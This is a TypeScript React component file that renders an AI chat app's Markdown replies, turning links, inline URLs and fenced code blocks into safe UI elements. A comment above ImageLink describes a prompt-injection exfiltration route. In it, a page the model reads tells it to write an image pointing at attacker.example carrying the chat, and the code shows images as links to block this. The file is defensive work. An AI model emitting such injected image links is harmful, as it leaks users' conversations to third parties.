import type { ReactNode } from 'react'
import Markdown from 'react-markdown'
import remarkGfm from 'remark-gfm'
import { Download } from 'lucide-react'
import { toast } from 'sonner'
import { fenceFile, isWholePage, saveFile } from '../lib/export'
import CopyButton from './CopyButton'
import FileCard from './FileCard'
import { loneUrl } from '../lib/links'

/**
 * Split into its own chunk (see MessageBubble): the markdown parser is a
 * large share of the app's JavaScript, and nothing needs it until a finished
 * reply is on screen -- the app shell can paint first.
 */
export default function MarkdownText({ text }: { text: string }) {
  return <Markdown remarkPlugins={[remarkGfm]} components={{ pre: CodeBlock, img: ImageLink, a: Link, code: InlineCode }}>{text}</Markdown>
}

/**
 * A link in a reply, opened in a new tab: on the phone the app is the only
 * window, and following a link in place would leave the chat. The address
 * shows on hover. react-markdown has already refused javascript: and other
 * unsafe schemes.
 */
function Link({ href, children }: { href?: string; children?: ReactNode }) {
  if (!href) return <>{children}</>
  return <a href={href} target="_blank" rel="noopener noreferrer nofollow" title={href}>{children}</a>
}

/**
 * Code, which a model often puts an address in: `https://example.com/docs`.
 * Inline code that is only an address becomes a link, still set as code. A
 * fenced block's text ends in a line break, so it is left as it is.
 */
function InlineCode({ children, className }: { children?: ReactNode; className?: string }) {
  const href = !className && typeof children === 'string' && !children.includes('\n') ? loneUrl(children) : null
  const code = <code className={className}>{children}</code>
  return href ? <a href={href} target="_blank" rel="noopener noreferrer nofollow" title={href}>{code}</a> : code
}

/**
 * An image in a reply, shown as a link instead of loaded. A page the model
 * read can tell it to write ![](https://attacker.example/?d=<the chat>), and
 * loading that image would send the chat there with no tool call to approve
 * (OWASP LLM02). As a link, nothing leaves until you choose to open it, and
 * the address is in plain sight. The Content-Security-Policy in
 * vite.config.ts refuses other sites' images as a second line.
 */
function ImageLink({ src, alt }: { src?: string | Blob; alt?: string }) {
  const href = typeof src === 'string' ? src : ''
  const label = alt?.trim() || 'image'
  if (!href) return <span className="image-link">[{label}]</span>
  return (
    <a className="image-link" href={href} target="_blank" rel="noopener noreferrer nofollow" title={href}>
      [image: {label}]
    </a>
  )
}

/** A fenced block's language tag, file-name meta and text, read from the hast node react-markdown hands a custom <pre>. */
interface HastNode { type?: string; tagName?: string; value?: string; properties?: { className?: unknown }; data?: { meta?: string | null }; children?: HastNode[] }
function fenceOf(node: HastNode | undefined): { info: string | undefined; code: string } | null {
  const code = node?.children?.find((c) => c.tagName === 'code')
  if (!code) return null
  const classes = Array.isArray(code.properties?.className) ? code.properties.className.map(String) : []
  const lang = classes.map((c) => /^language-(.+)$/.exec(c)?.[1]).find(Boolean)
  // ```markdown meal-plan.md -- the words after the language land in meta.
  const meta = code.data?.meta ?? undefined
  const text = (code.children ?? []).map((c) => c.value ?? '').join('')
  return { info: [lang, meta].filter(Boolean).join(' ') || undefined, code: text }
}

/**
 * A fenced block with its tools in the corner: copy its text, and -- when
 * its language has a file form (a Markdown block as .md, a CSV as .csv) --
 * save it as a file. A block the model named as a file (```html page.html,
 * ```markdown letter.pdf) is shown as that file instead: see FileCard.
 */
function CodeBlock({ children, node }: { children?: ReactNode; node?: HastNode }) {
  const fence = fenceOf(node)
  if (!fence) return <pre>{children}</pre>
  const file = fenceFile(fence.info, fence.code)
  const named = !!file && (fence.info ?? '').split(/\s+/).includes(file.name)
  if (file && (named || file.convert || (file.type === 'text/html' && isWholePage(fence.code)))) return <FileCard file={file} text={fence.code}>{children}</FileCard>
  return (
    <div className="code-block">
      <pre>{children}</pre>
      <div className="code-tools">
        <CopyButton text={fence.code} label={file ? `Copy ${file.name}` : 'Copy code'} />
        {file && (
          <button
            type="button"
            className="code-save"
            aria-label={`Save as ${file.name}`}
            title={`Save as ${file.name}`}
            onClick={() => { saveFile(file, fence.code).catch((err: Error) => toast.error(err.message)) }}
          >
            <Download size={13} aria-hidden="true" /> {file.name}
          </button>
        )}
      </div>
    </div>
  )
}
